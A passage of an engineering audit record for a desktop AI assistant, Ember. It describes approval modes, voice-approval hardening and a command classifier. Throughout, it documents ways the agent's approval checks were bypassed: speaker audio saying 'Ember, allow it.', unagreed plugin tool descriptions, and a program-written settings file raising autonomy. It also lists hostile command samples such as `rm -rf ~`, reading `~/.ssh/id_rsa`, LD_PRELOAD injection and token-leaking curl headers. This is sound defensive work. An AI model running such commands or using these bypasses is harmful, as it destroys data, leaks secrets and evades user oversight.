### Product audit fixes, ninth round (2026-11-12 to 2026-11-13)

After round eight each area was rated again at 01493d0 (main). The re-rate was cut short by the usage limit: twelve
areas have a re-rater's score, one of them (models, providers, extensions and projects) a challenger's too, and the
companion and Ask has neither. The other eleven challengers and the companion's re-rater are deferred to round ten, so
no second score is recorded for those areas here. Scores (re-rater): commands, WSL and SSH 6.8; listening 7.2; models,
providers, extensions and projects 7.3 (challenger 6.6); memory 7.8; tasks and approvals 8.3; first run and setup 8.4;
safety and privacy 8.5; speaking 8.5; reliability and platform 8.6; accessibility and copy 8.6; Home 8.6; install, docs
and developer experience 8.8. The re-raters listed 10 P1s, 48 P2s and 104 P3s, each area's known gaps for the three
slices the owner decided on 12 November and main didn't have yet among them (-r9-K1 to -K3: the approval modes, first
run's defaults, the vault); the one challenger added five P2s and two P3s (integrations-c9-1 to -c9-7) and rated
integrations-r9-6 higher. The P1s: commands' seven (tmux and its like typing into the user's terminal; a command handed
to a program as one quoted word or after an exec verb; `python3 -m <tool>` skipping the tool's row; database wipers and
deployers with no row; downloaded code run through option values, runners, compilers and fetch tools with no row; a
file's contents leaving in a URL or a header: commands-remote-r9-1 to -r9-7), listening's two (the computer's own sound
saying yes in the moment after Ember's read-out, and “Ember, allow it.” out of the speakers taken in the answer window
and a conversation: voice-listening-r9-1, -r9-2) and integrations' one (a plugin's server showing the model a tool
description nobody agreed to: integrations-r9-1).

The round did two things together: it built the owner's decisions of 2026-11-12 (the section above) and it fixed the
re-rate's P1s and P2s. Of the decisions, slice 3 (the approval modes), slice 4 (first run's defaults under one
agreement) and slice 5 (the vault) are on this tree, with a second, independent review of slice 2's voice lane (spoken
answers, merged before the round in 338c5cf and 02b7089) and of its review's V-8, whose findings (V2-S1 to V2-S10, V2-F1
to V2-F13) became two of the voice lane's packages. Nine lanes, each in its own worktree off 01493d0 with its packages
one after another: modes (slice 3: builders A to E, then package modes-y9), slices (slice 4, then the vault in three
packages, vault-1 to vault-3), voice (voice-safety, voice-product, voice-roomtalk, voice-answer-take), product
(product-safety, product-ui, product-platform), commands (commands-held, commands-closed, commands-classes), memory,
integrations, and two for what CI found (cifix, evalfix). Three more jobs, each in a worktree of its own, brought the
last of it together: one merged the vault, one the command classes and then a fourth commands package, commands-runners,
and the final merge joined them (below). Each package: a fix with a test seen failing first, an adversarial reviewer
(-x9-N), a repair, a second reviewer (-y9-N) and, where that review had a P1 or P2, a resolve step told to correct or
revert and design nothing new. An integrator merged at checkpoints, ran the gate on each merged tree and the two safety
harnesses (the policy proof and the commands comparison, both rebuilt this round; the comparison's corpus is more than
twice round eight's), and pushed. The merges, in order: commands-held's fix (97dce08), voice-safety's fix (ddab162), the
modes' builders A and B (930fade), commands-held's repair and resolve (ca2daf4), integrations (bec8fde), memory
(446846b), the modes' builders C and D (4a602a1), voice-safety's repair (a91c646), integrations' and memory's last
repairs (53a44ae, f2dbe1d), commands-closed's fix (133bcbf), voice-product (dc4dbe8), product-safety (a56027a), slice 4
(64cddeb), the modes' builder E and slice 3's repair (9b52239, the third checkpoint), voice-product's resolve (1de2485),
commands-closed's repair and resolve (a2d10ab), cifix and its repair (03ebf5c, 1446548), product-ui (815a53e),
modes-y9's fix and repair (3d9b4f2), product-platform (0fa8bf0), modes-y9's resolve (681c36a, the fifth checkpoint) and
voice-roomtalk (a3cf645); then voice-answer-take (237fd04), the command classes (f739499), the vault (21f7426), this
record's first pass (ea276ea) and, after the final merge's repairs (dfbac18 to eaab87f), commands-runners (fa19f89). At
a3cf645 the round is 266 commits, 27 of them merges; at fa19f89 it is 367, 34 of them merges (29 on the first-parent
line), each with a signature header and the session's trailer and none with a co-author line (counted on the tree; the
machine that counted has no allowed-signers file to verify them against).

**Slice 3, the approval modes** (the modes lane). Builder A: Home › Apps & privacy has one choice of how Ember asks in
place of its three switches, starting with Interactive (`settings.approvals`), the mode in force is worked out in one
place, an organisation can cap it with `approvals.maxMode`, and choosing a mode is an `autonomy` audit entry with the
mode, `via` and `verified` (2b8a489, 0b018b7). Builder B, the causes of the owner's report of an Allow that did nothing:
a question nobody answered is no longer taken as the user's no (ac6bad2); once the user takes the mouse back, Ember asks
before any borrow for the rest of that task (157930d); a step or command the user said no to is refused when sent again,
without a question (e1687ea; tasks-approvals-r9-1, commands-remote-r9-8); and an Allow about a web page's control holds
when only the rest of the page changed (a865a5f). Builder C, Assisted: a step that would ask is first checked against
the user's own words by the hardened one-shot reviewer, inside the policy's own gate (`PolicyEngine.assist`); a match
goes ahead, announced, and no match, no answer, an error or a timeout asks; a task without the user's own words asks
without the check; a command that would read or print secrets or outlive the kill switch is never cleared, nor one over
4,000 characters reviewed in part; `features.aiReview: false` keeps the check off for app steps too; its card says a
lighter model decides and can be wrong (f66f35f, 3350b21, 6f6d411, 2a97ddc, c98ac1f, cacbde6). Builder D, Autopilot:
every step in an app, a dangerous command with its Stop, the extensions gate's questions and a remote's own gate 2
questions are announced instead of asked; a command the user's own words rule out, a secret a wrapper hides from the
classifier and a remote's ban on Autopilot keep the question; prompts, pictures, Stop, the limits and first-use cards
are pinned as kept; after a takeover Autopilot borrows nothing more in that task; its card puts the risk first (f3ddb36,
413b028, b37227e, e2af103, 209309b, f31a450, 4f2aa52, 533a644). Builder E: “Ember, switch to Autopilot” and the other
modes' names by voice, under the settled rule, while typed words and a pressed suggestion never choose a mode that asks
less (Home opens at its row instead); the eval's safety gate is measured in Interactive, with three of its 40 tasks kept
below it (`"mode": "asking"`) because a question is their point; Home and the docs say so (67d473c, beb16d9, 0707e7c).
At the slice's end (0707e7c) the policy proof against main passed with every mode live: 287,678 steps, none weaker or
stronger below Interactive; Interactive decides as main's Work without asking with every scope and the app switch on;
Assisted with a check that never matches, throws or answers nonsense decides exactly as Interactive; against the state
that asks, Interactive no longer asks 97,938 questions, Assisted with a check that matches 253,400 and Autopilot 255,704
(of its app steps it asks none), and none loses its “You didn't ask for this” flag; every refusal (secret and password
fields, the user's terminals, security windows, Ember's own windows, never-look windows) stays one in every mode; 24
hard checks pass.

Slice 3's first reviews (x9s for safety: three P1s and a P2; x9p for product: one P1, four P2s, two P3s) were repaired
in eleven commits. Services, scheduled jobs, startup entries and registry writes count as outliving Stop, so neither
Assisted nor Autopilot lets them through (fb4fc47; modes-x9s-1; in the comparison 3,908 Autopilot cases outside the
mode's limits became 0). A settings.json written by a program can no longer raise the mode or agree to a card: while
Ember runs a change read from the file never does, and at start a mode above Interactive and Assisted's and Autopilot's
agreements count only where they match a seal kept with `safeStorage` (`approvals-seal.bin`, 0600, written after each
change made in Home, by voice or by typed words; until it is read Ember is at most in Interactive), and policy refuses
steps other than reads in a window titled with Ember's data or policy folder (9f0fd3c; -x9s-2, -x9p-5). The refused step
done another way (Ctrl+Enter, “Send Now”, Send in a second compose window after a refused Send) is refused too (445b38b;
-x9s-3; its “every kind” fallback is what CI then caught, below). A risky control's Allow is bound to the page's
headings and paragraphs as well (4daa1db; -x9s-4). Home's note says that as root or an administrator Autopilot runs
commands without asking (d6bcd3c; -x9p-1); choosing Assisted or Autopilot keeps its card's risk paragraph in view
(e3297c2, 4b0c031; -x9p-2); an existing user who hasn't agreed to Interactive's card is told once a run why Ember still
asks before an ordinary step (a3cb5a7; -x9p-3); Assisted's card names what the check is sent, at
`FEATURE_CONSENT_VERSION.assisted` 2 (f431ce2; -x9p-4); and the note under the modes and the docs on the system's
Settings say what the engine does (c81a366, 9739aba; -x9p-6, -x9p-7).

**Package modes-y9.** The second review, at the third checkpoint (9b52239), found four P1s and five P2s; its fix (five
commits to 02ad227), a review of that (two P1s, four P2s, a P3), a repair (seven commits), a second review on the merged
tree (two P1s, seven P2s, a P3) and a resolve (3d9b4f2..2671810) followed. What happens now. A downloaded program handed
a key, a token or a word Ember can't resolve is a secret's command, `secret.handed-to-download`, and asks in every mode
and at a remote's gate 2 (5c64418, 5ac0b04, 771b1a6; modes-y9-5, modes-y9-x9-2, modes-y9-y9-6); one pointed at Ember's
own settings is refused (771b1a6; modes-y9-y9-9, treated as a P1). Code planted to run later counts as outliving Stop:
ten more rule ids, then a list of the `unclear.*` ids (a D-Bus message, a WMI or CIM call, an alias, a trap, a
coprocess), with a unit test that reads the classifier and fails on a rule id nobody has judged (a54bacc, f7f4058;
modes-y9-1, modes-y9-x9-3). Assisted never clears a program Ember doesn't know, nor a command behind `bwrap`,
`firejail`, `envdir` or `expect` (a54bacc, 67c0b28; modes-y9-6, modes-y9-y9-5); one predicate, `keptQuestion`, replaces
`NEVER_REVIEWED`. For a risky control the Allow is bound to all the page's text outside its feeds and to the names of
its other controls, a clock, a control's own counter and an English list of counts a page gathers by itself let through
(ca2717c, bf31ea6; modes-y9-3, modes-y9-x9-5, -x9-7), and to text in a list or a table that names money (2671810;
modes-y9-y9-8, partly). Words that hold a command back (“leave”, “keep”, “not yet”, “later”, “until”, “tomorrow” and
their like, read part by part of the request) keep Autopilot's question, and the card says “Your words say to leave this
or to wait, so Ember asks first.” (6ef215b, f2eb60a, 0edd6de, d706d4d; modes-y9-4, modes-y9-x9-4, -x9-6, modes-y9-y9-7).
And the rule for what a no means was rebuilt three times, ending at the integrator's steer (Settled 3 to 7 below):
02ad227 and 667893a widened the matcher of “the same thing” (a deletion reworded as code, a move or an API call; a push
of HEAD or `@`; a refused command done in an app and the reverse; modes-y9-9, -y9-2, -y9-8, modes-y9-x9-1 and the
eval-fix lane's findings, evalfix-x9-1 to -x9-3, the third being that lane's L1: after a no to a risky step of no kind,
a later risky step in that app that names no kind itself, a refused “Add comment” then Ctrl+Enter, asks, never checked,
and in Autopilot is refused); the second review still found a refused push sent again by the remote's URL and `rm -rf
build` announced after a no to a deletion Ember couldn't read (modes-y9-y9-1, -y9-2), and found the wider matcher
refusing the user's own commands by a word of a window's title (modes-y9-y9-3, -y9-4); the resolve reverted two commits
of an earlier resolver that widened the matcher again (d92ce71 reverts 3b77516 and bf97ce0, which stay in the history)
and built the steer instead (1772ee0): refused without a question is only the same step or command and what is
recognisably the same thing done another way, and everything else that may be it asks, in every mode (rule
`refused-like`, the card's “You said no to something like this earlier in this task.”). On the review's fourteen probes,
the seven where a refused push or deletion came back another way, which Assisted checked and ran and Autopilot announced
and ran, ask in all three modes with nothing checked or announced; a no to a page's “Delete repository” no longer
refuses `rm -rf firefox` by its window's title, which asks.

**Slice 4, first run's defaults** (the slices lane; c863e4e, 9bfda93, then a2f6c2c to 04d1c88 and 3e1916a). First run
shows, between “Before Ember starts” and the agreement, a row with a switch for each of commands on this computer,
memory, “Hey Ember” with spoken replies, screenshots for tasks and Interactive, each with its own card's full text, read
from the one source its own card uses; the one agreement records the consent first and then turns on each row left on,
as that row's own card would (a row that fails to save says so and stays off; if the consent itself can't be saved
nothing is on). Voice Match isn't among them; without the speech models the listening row is off with a reason, and
nothing downloads; a row the organisation's policy turned off shows managed, and under a lockdown every row is locked. A
returning user sees only Interactive's row, while its card isn't agreed, and keeps every other setting.
`CONSENT_VERSION` 9, with its line in `CONSENT_CHANGES`. The first review (three P2s, three P3s) and the second (one P2,
one P3): a row switched off, or one that can't be turned on, is written off with the consent itself, so no row is on
that its note says is off (a2f6c2c, 89d1993, 3e1916a; slice4-x9-1, -x9-2, -y9-1); the returning user's line is true
where Interactive is already agreed or managed (1fefbca; -x9-3); first run's listening row and Home's card record the
same thing (c12477a; -x9-4).

**Voice.** voice-safety (the second review's V2-S findings; 01493d0..3a43a81): every fix but one takes fewer spoken
yeses; a no is anyone's in every window. On Linux with parec, what sounds in the speakers' stream after Ember's own
voice left it is other sound at once, and on Windows the output watch counts sound from 0.4 s after its last look at
Ember speaking (f7eb99c; V2-S1, voice-listening-r9-1: 7 of 72 such yeses taken on main, 0 of 72 after). “By name” in the
answer window, a follow-up and a conversation means the user said it: a name the speakers' stream said answers nothing
(3b854ee, 66186dd; V2-S2, -r9-2: a video's “Ember, okay.” and its like 25 of 80 taken on main, 0 of 80 now; after the
user's “Hey Ember” and a pause, a video's “Ember, allow it.” 28 of 40, now 0 of 40; the user's own by name 75 of 80
before and after). A request leaves the answer window only by a wake's two stages, so room talk is no longer sent to
Copilot from it (4912ca9; V2-S3, -r9-3: 8 of 8 left the window on main, none after). A nameless yes is judged on its own
speech in every nameless window, and one in a wake's own window is dropped where other sound is known to play (6500aa1,
ff1dd2c; V2-S4, V2-S6, -r9-4). A no is never dropped as over other sound (48dac19; V2-S7, -r9-5). In the answer window,
without the name, only “stop” itself stops (74d8f50; V2-S8). A follow-up window dates each thing said from its own start
(f5194f5; V2-S9). “Okay, thanks.” is a yes (1e43271; V2-S10: the one fix that takes a yes not taken before). V2-S5
changed only the docs and §2: a yes asked only by the voice's rise (“Okay?”) is written “Okay.” and taken (21 of 28
synthesised clips). Its review's four findings (two P2s, two P3s) were repaired: the Windows watch's first look alone
may hold Ember's last sounds (74fa1fe: a call's “Okay.” begun 160 to 480 ms after the read-out 0 of 25, where the review
took up to 12 of 25); what played before Ember's voice is carried 1.3 s, not a fresh 2.5 s (af044ea); a speech whose
loudness at the microphone follows the stream's from 1 kHz up is the speakers', so a loud hum in the stream no longer
hides a page's own “Ember, allow.” (daa45be: 0 of 48 at 50, 120, 200 and 300 Hz, where the lane had taken 6 of 48 and
main 22 of 48 at 200 Hz); and an answer dropped over other sound that began with the name gets a line of its own
(3a43a81).

voice-product (the second review's V2-F findings; ten commits to 6744269, a repair to fca9cd6, a resolve to 5d1ae43):
with Voice Match on, the locked line no longer calls the owner's own one-word yes another voice's, and Home says to
answer in a few words (557ec8a; V2-F1, -r9-6); each refusal line is said aloud once a question (3bfdc5e; V2-F2, review
V-8: the locked line once instead of five times in 58 s); Home says per platform where a bare answer needs no name
(545ae34; V2-F3, -r9-7); the status line says “Listening for your answer…” while the answer window is open and, when it
closes with the question still up, “To answer by voice now, start with my name.” (32a54e6; V2-F4, -r9-8); a near-miss
answer while a question waits gets the unclear note instead of going to Copilot (eb5a2db; V2-F5, -r9-9); every CI job
fetches the second test voice, so four real-model tests no longer skip (ae95c5d, df251fb; V2-F6, -r9-15); eleven more
everyday yeses and ten noes are taken (“you may go ahead”, “I approve”, “don't do that”, “absolutely not”), and a yes
asked as a question in its words is never an answer or a request (3133cba, eb5a2db; V2-F7, -r9-11); a refused spoken yes
says what really happened (0178117, 3bfdc5e, 6744269; V2-F8 to V2-F10). The review (a P1, four P3s) and the second
review (two P1s) found three ways the package itself took or lost too much, all corrected: others' “okay” after the
user's bare “Hey Ember” in a busy room went out as a yes by name (85617ab; voice-product-x9-1); “No, stop the task.” and
its like were taken for a near-miss answer and no longer stopped anything (2a21adc; -y9-1); and “Okay, Ember.” sent as a
yes by name could not be told from a video's on Windows and macOS, so that line of eb5a2db was removed, not patched
(5d1ae43; -y9-2).

voice-roomtalk came from CI (below): on a spotter stream never reset between sessions, “A number of people called
today.” left the answer window as a wake's request in 1 of 80 kept renditions on WebAssembly and 2 of 80 on the C API.
The spotter had reported the bare name and `CALLED_AS_WORD` took “a number” for it. Now a name counts in the answer
window only where the spotter fired and the recogniser wrote “Ember” itself, a “Hey Ember” spotted there is checked
against a pre-roll as from idle, and every wake by the whole phrase is checked again on the whole of its first speech
(bdc31ad: 0 of 80 on both builds; of 160 real wakes per build none lost, and “Hey Ember, what time is it?” in the answer
window whole 16 of 16 where it was 9 of 16). The second review's leak from idle (talk with a greeting, “they”, “embers”
or “Emma” in it that the spotter takes for the phrase: 20 of 24 sent) is 0 of 24, with the 256 kept real wakes decided
as before on both builds (5be5ba9); 280a32e is the test's. Its first review's two P2s and two P3s were repaired in three
commits (78ba3c7, 85e0553, 6a31e2c), -x9-2 left to the owner (below).

**Product.** product-safety (a56027a): Enter in a dialog that asks or warns, while none of its buttons has the keyboard,
and on Windows a bare letter there, asks every time, since Ember can't tell which button it presses (976ef24, 8b4f713;
safety-privacy-r9-1, product-safety-y9-1: 18 of the probe's 19 focused controls went unasked, 15 now ask and the other
three back off or only show more); warning controls under the names browsers and mail apps give them (“Keep dangerous
file”, “Continue to HTTP Site”, a bare “Keep” or “Open” under a dialog's words of danger, “Show images” in a mail app)
ask every time, read from the dialog's words and never a window's title (fef6c98, 78a7f1a, 7eb5fd1, dabf84f, dcaf251;
-r9-2: 11 of 13 product names went unasked, now none); Linux's default never-look list gains six password managers, for
new installs and Restore defaults (c306ed6; -r9-3); the log redactor hides the value after any Authorization scheme and
`…PASSWORD=` (eee34b9, a611d44; -r9-4); and a key that types a character is audited as a count (a180a59; -r9-5).
product-ui (815a53e): a task's question no longer throws away the conversation's answer still streaming (afe38fd,
60c8a88; tasks-approvals-r9-2); Task activity marks the task whose question is up (704626d; -r9-3); a Voice change made
under a policy or a lockdown no longer writes the forced values into the user's own settings (26db479; home-r9-1); first
run's model check works against a service that lists more than 50 models (520fb69; first-run-r9-1) and its Try again
line clears (94dd0a6; -r9-2); a background task's end is said on a composited desktop too (494e708; accessibility-r9-1);
no consent card in Home takes a doubled or held key as agreement (e381875, e52d1f5; accessibility-r9-2, home-r9-6); and,
of the P3s, tasks-approvals-r9-4 to -r9-6 and -r9-9, home-r9-3 and -r9-7, first-run-r9-8 and -r9-11, accessibility-r9-5
and -r9-6. Its review's P1 was the package's own: the prompt window retitled “Ember needs you” was no longer known as
Ember's own, so a click on its Allow by the model would not have been refused; the title is in the policy's list again,
pinned to the window's own title (093f59e; product-ui-x9-1). product-platform (0fa8bf0): Ember's English words after a
passage in the system voice wait their turn (2755a75; voice-speaking-r9-1); a passage in another language after an
English lead-in is read in that language's voice (9377ed3, 58ffe3e; -r9-2: the passage was wholly Ember's English voice
in up to 14 of 16 runs a language, now 0 of 16 for eight languages; short Italian and Portuguese messages left); “Read
it out” says why when no voice can say the answer (c585b9f; -r9-3); with the user's inotify watches used up Ember names
`fs.inotify.max_user_watches` and the setup check has a row for it (82453ab; reliability-r9-1); a Sign out on a disk
that can't be written holds for the run and says it wasn't saved (5c3807c; -r9-2); a connection the firewall refused is
still called the network's (d24d92a; product-platform-y9-1); and reliability-r9-3 to -r9-5, install-docs-r9-3, -r9-5,
-r9-7 and -r9-9, part of voice-speaking-r9-6, and four flaky tests.

**Commands.** commands-held (97dce08, ca2daf4): the rebuilt comparison found 247 cases (131 commands, six families) at
main that decided less safely than 4d64d3a outside the allowed kinds, all since round seven, each an option table
corrected to the tool's manual: `sudo -h host rm -rf ~` asked where it was refused, and `git commit` behind `-S`,
`redis-cli` behind `--tls`, `parallel` behind value options, `env --block-signal ls` and a program named like an `if`
word ran where they asked. Each row is now judged by its table and by the table as it stood at 4d64d3a, and where the
two read the line differently the stricter verdict and every danger either named stand (3408cfb and the commits after
it; rule `unclear.option-value`). A fuzz of every changed option then found the same kind outside the corpus (2,462 of
270,331 commands, 25 more rows held; then 3,901 lines where a switch behind an option changed the reading, and 709
behind count options), all held. Its reviews found three P1s in the mechanism (state left by main's reading: Ember's
folder in a variable no longer refused, a download mark stopping a script being read, `read` notes overwritten) and, the
second, two more (what follows the end of an `&&` chain that moved the folder judged only in that folder); all repaired
(9e1f007 to b844449, 2fb4b19). commands-closed (133bcbf, a2d10ab), the integrator's decision recorded in §2 “Commands”:
the classifier's default is closed. A program with no row asks (`unknown.program`, “It runs a program Ember doesn't
know.”) unless it is on the list of ordinary programs (754 names: tools that read, list, measure, convert, compile, test
or build what they are given) or given by a path in the task's own folder, and a tool's verb its row doesn't know asks
(`unknown.verb`, 64 tools); the user's own words naming the program and each plain word it is given announce it
(“Running rails db:drop, as you asked.”). A fixture of everyday commands, 460 at the fix and 490 by the package's end,
runs with no question. Its reviews (a P1, five P2s, two P3s; then a P1 and six P2s): a mention is not a request (“as you
asked” needs a request clause whose verb acts on the tool: 5bedd60; commands-closed-x9-1); the command a known runner
runs for its user is read (`stack exec`, `cargo watch -x`, `nodemon --exec`, hyperfine, entr: bb2e75f); a `cd` no longer
makes any folder the task's own (4061450); a script of the task's own folder calling an unknown tool runs as on main
(dff8753); changing verbs came off the list (3c55702); and busybox and toybox are judged as the applet they run, after
the first version ran `busybox sh run.sh` where every baseline asked, which the comparison caught at the third
checkpoint (946f040, ced4c67, 1a828a5; -x9-6, -y9-1).

**Command classes** (the commands lane's third package, commands-classes). The re-rate found the commands P1s and P2s as
classes of command, so the package fixed each class rather than each line (probed with the re-rater's own files and a
table of spellings per class, on four POSIX targets and the Windows shells where they differ), and filed the
classifier's side of the modes' second review (modes-y9-1, -5, -6 and -7). The fix, from f0d1225, is 14 commits to
fdb9953 (the last two repair what the whole unit run and the comparison found in the first twelve); its review
(commands-classes-x9-1 to -x9-9: 7 P2, 2 P3) was repaired in 8 commits to e712b69; its second review (-y9-1 to -y9-11: 1
P1, 9 P2, 1 P3) was resolved in 10 commits to 7dbaabc. Every change makes Ember ask or refuse more; none asks less than
main, 848a566 or 4d64d3a. **Typing into the user's terminals** (commands-remote-r9-1, x9-1, y9-4): `tmux send-keys`,
`zellij action write-chars`, `kitten @ send-text` and `nvr --remote-send` asked as unknown programs, which the user's
own words naming the tool could announce, and `screen -X stuff` ran as an interactive program. They are refused now, by
a new kind of refusal, “terminal” (rule `ember.terminal`, “Ember won't run this: it would type or run commands in your
own terminal or editor.”): the typing and running verbs of tmux and byobu (a verb written short, `s` or `display-m`, is
read as every one of tmux's 93 commands it is a prefix of, and the strictest decides; its options are read as getopt
reads them and `tmux -c` as a command), `screen -X`, zellij, kitty's and wezterm's remote control, `it2api`, an editor's
`--remote-send` and `--remote-expr`, `emacsclient -e`, Guake's `-e`, a desktop-bus `sendText`, an osascript's `do
script` for Terminal or iTerm and `wt -w <window>`; what only prints a pane or a buffer asks as a secret
(`secret.terminal`, kitty's `ls` too: it prints each window's environment and command line). 77 spellings on four POSIX
targets, 4 on the two Windows shells and 25 shortened tmux verbs refuse; it is what CLAUDE.md's “never types into the
user's terminals” says. **A command handed to a program** (r9-2, x9-4): with “run frobnicate” in the user's words,
`frobnicate 'rm -rf ~/Documents'` and `frobnicate --exec 'npm publish'` were announced and `fd -x mkfs.ext4 /dev/sdb1`
ran. The handed command is read now (one quoted word whose first word names a program with a row, an exec-like option's
value, the words after `--`, and what a script that a shell, an interpreter, tsx, bun or a batch file runs is handed)
and adds `unclear.hidden-command` behind a program Ember doesn't know; the project's own script is judged by the handed
command alone. **Launchers and runners** (r9-3, modes-y9-5, y9-1, y9-2, x9-6): `python3 -m <tool>` is a payload of the
tool, and a versioned name takes its row (`python3.12 -c`, `node20 -e` and `pip3.12 install` ran or were misread); the
package's own command line behind npx, `pnpm dlx`, `bunx`, `deno run npm:` and 17 runners is judged beside `escape.npx`;
pm2 and forever start anything but a listing or a stop (`escape.pm2`, `escape.forever`: a script's name or an option's
value read as the verb counts); yarn's plugins and policies, `mise exec`, `nix shell`, `pixi run`, `devbox run` and
`direnv exec` are read. **Wipers, deployers and downloads** (r9-4, r9-5, r9-6, x9-2, x9-3, y9-5, y9-9): a script's
destroying verbs are judged (36 database wipers and 13 deployers on four targets ask, 15 everyday lines run; `db:empty`,
`cleardb` and `migrate:refresh` ask, `cache:clear` and `-- --prod` don't); a program that isn't a plain reader asks
(`escape.run-downloaded`) when a download, or a folder holding one of its files, is named anywhere in its words, in an
option's value, a variable set in front, a response file, an archive 7-Zip or RAR unpacked or a later `export`; 18
readers and fetch tools given an option that makes them run or load a file are no readers for that line (`READER_RUNS`).
**What leaves in a request** (r9-7, x9-5, y9-6, y9-7): a fetch tool whose address holds a substitution that says more
than little, a variable the line filled from a command or a read, curl's `-H @file` or a file on httpie's input is
`send.contents` (a publish; 30 spellings on four targets), as is xargs with a replace string feeding a sender; a cloud
metadata address is read as a resolver reads it (one number, hex or octal parts, a trailing dot); `npm`, `pnpm` and
`yarn config get` of a key that holds a credential and composer's `github-oauth` and `http-basic` keys are
`secret.program`. **Secrets** (modes-y9-6, r9-9, x9-7, x9-9): a word Ember can't resolve that expands a variable named
like a secret is `secret.env` in every mode, for known programs and unknown ones, in PowerShell and in cmd; `curl -H
"Authorization: Bearer $GITHUB_TOKEN" …` and `npm test -- --token=$NPM_TOKEN` ran on main and ask now, a behaviour
change beyond the findings. Recorders and ffmpeg with a capture device are `secret.record`, key listings and `terraform
output -raw` `secret.cloud`, a file named for a secret is read as one, and redaction gains 16 shapes, among them an
Azure Key Vault secret printed with its tags. **What outlives Stop and what a later command obeys** (modes-y9-1, r9-11):
`brew services` and `snap start` and its like add `service.change`, `flatpak run` `unclear.gui`; `npm config set`, `yarn
plugin import`, `gh config set` and the like are `pkg.config`, and `git remote set-url` and a remote's address in `git
config` `git.config.remote`. **The user's words** (modes-y9-7, r9-10, y9-8): a program Ember doesn't know is announced
by them only when every option, number, host, address and path outside the task's folder is written out in them and no
option is named for detaching or for a secret; a deletion the words hold back or narrow in a later clause (“first”,
“only the logs”, “make a copy”, “to the trash”, a stash) asks, 30 of the re-rater's 30 lines (21 before); `python3 -m <a
module Ember doesn't know>` asks, a second behaviour change beyond the findings. Seven cases of posix.json that
announced (`mytool ../other`, `mytool ~/Documents`) ask now, and `tmux -c 'rm -rf ~'` refuses. The re-rater's own probe
files, before and after: what ran of send.json 22 to 7, what was announced of copy.json 9 to 0, what refused of e.json
36 to 252, of f.json 9 to 49.

**The command classes meet the modes** (the integration job, in a worktree of its own: the merge a52cb7f onto 681c36a,
repaired and resolved to 465bb55, and into the round at f739499). The merge had no textual conflict and broke three
tests of the modes lane, each seen failing first and settled in the merge commit. The test that every rule id has been
judged for outliving Stop (modes-y9-1) found six new ids: `pkg.config` is held (Assisted's check never sees it and
Autopilot asks, `npm config set registry` too, since the classifier doesn't say which key is set and `script-shell`,
`pager` and yarn's `yarnPath` name code every later command runs); `git.config.remote` and `send.contents` were looked
at and left to the modes as a system change and a publish; `secret.terminal` and `secret.record` are secrets (never
checked, Autopilot asks); `ember.terminal` is the classifier's refusal, which no mode sees. `npx frobnicate
--port=$PORT` asks where the modes lane announced it (the lane reads a variable among a package's words as
`unclear.unresolved-arg`), so the test now pins the question. Gate 2 on a remote returns the classifier's secret
findings beside the handed ones, and its test pins both. The merge's review (the commands merge's integ-x-1 to -x-5: 3
P2, 2 P3) found: 170 cases (18 commands) looser than the round's own tree at 681c36a, which the proof had no baseline
for (x-1: the env launchers, and terminal listings that print session and tab names); a downloaded program told to
detach, announced in Autopilot (x-2: `escape.background` now); Autopilot announcing a deletion the user's words hold
back (x-3: “…but move it to the trash”, “…but ask me first”; `heldByWords`: asking to be asked first holds any step the
words name, and a copy first, “only …” and the trash hold a deletion); a git address that names a helper program (x-4:
`<helper>::` is `unclear.git-ext`, as `ext::` was, in the positions listed under Left); and this record (x-5). Four
repair commits (ecb1939, 26b0a3c, 27d1b60, afb37c5), and from then on the proof takes the round's own tree (681c36a) as
a fourth baseline. Its second review (integ-y-1 to -y-7: 1 P1, 1 P2, 5 P3) found that the lane's row for the env
launchers (`cross-env`, `cross-env-shell`, `dotenv`, `dotenvx`, `env-cmd`, `with-contenv`: “they only set variables, so
the command after them decides”) never judged the variables they set or the file they load: lines setting CC, LD_PRELOAD
or NODE_OPTIONS ran unasked in every mode, which asked at 681c36a (y-1, P1), as did a downloaded env file (y-2, P2). By
the integrator's steer the row came out whole (817f630): the six ask as programs Ember doesn't know, as at 681c36a,
whatever they are handed (Settled (9), below). y-5 (a downloaded program told to detach) is fixed where it is run by its
path or as a shell's script (6713a48); y-4's wording is corrected (465bb55). Proof on 465bb55 (283,658 cases, the
default and the four modes, against 681c36a, 4d64d3a, 848a566 and main): 0 new failures (100 against 681c36a, all
recorded, over nine commands that ask there and run now: zellij's session listings and `--version` (69), `kitten @
get-colors` (17), `nvr --serverlist` (7) and `it2api --help` (7), each judged intended), 0 weaker asks, 0 unproven and 0
outside the mode's limits (the lane alone, without the modes' list of what outlives Stop, had 554 and 1,570); looser on
purpose 527 in Interactive and in Assisted with no match, 44,350 in Assisted with a match, 79,451 in Autopilot; stricter
than 4d64d3a by 52,659 and than 681c36a by 5,866; the guard trips (46.4% of what 4d64d3a ran on the classifier probe,
44.4% on the flow probe). `npm test` 16,418 passed, 15 skipped, 0 failed; the policy proof was not run (nothing under
policy, the worker's action path, hands or perception changed). The third check (z: 1 P1, 2 P2, 2 P3) found four faults
older than the round (three the same on main) in what a package manager or the project's own launcher hands on, and a
test pin the resolve had weakened: package commands-runners.

**Commands-runners** (a fourth commands package, on the integration job's branch: fix 5faa7c4 to a08847c, repair b236945
to 589e3b7, resolve 9eef84f and 596db8e; merged at fa19f89). A package manager's own line was judged by its name alone,
so `yarn cross-env X=y cat ~/.ssh/id_rsa`, `yarn node -e rmSync`, `npm run build -- ~/.ssh/id_rsa` and
`./node_modules/.bin/cross-env LD_PRELOAD=… jest` ran unasked in every mode (integ2-z-1, P1; -z-2 and -z-3, P2; -z-4 and
-z-5, P3). What npm, yarn, pnpm, bun and corepack (also pinned, `corepack yarn@4 …`) run by a script's name or hand on
to a program, what `node` hands a tool under `node_modules`, a `node_modules/.bin` path and npm's `.cmd`, `.bat` and
`.ps1` shims are now judged as the same words without the manager: a launcher or a program with a row is that program's
own line, any other name is the project's script and the words it is handed are read as an unknown program's. A
`NAME=value`, `name:value` or joined word is never taken for a plain file the user's words could announce, and a risky
assignment is never announced by words that name only the program. Tools known only by their verbs (tsx, ts-node, lerna,
nx, next, pre-commit) are judged behind a manager (commands-runners-y9-1, P1: they ran). `yarn env` and `npm run env`
print the environment (`secret.env`); a script's everyday name that is also a program (`pnpm format c:`, `pnpm watch
'…'`) is read as the program too. Its review (x9-1 to -x9-6: 2 P1, 4 P2: `name:value` words announced, `corepack yarn@4`
read as nothing, a bin with no row through node, the Windows shims, runner spellings that dropped `unknown.program`,
`pnpm format c:`) was repaired in 6 commits; its second review (commands-runners-y9-1 to -y9-3: 1 P1, 1 P2, 1 P3) was
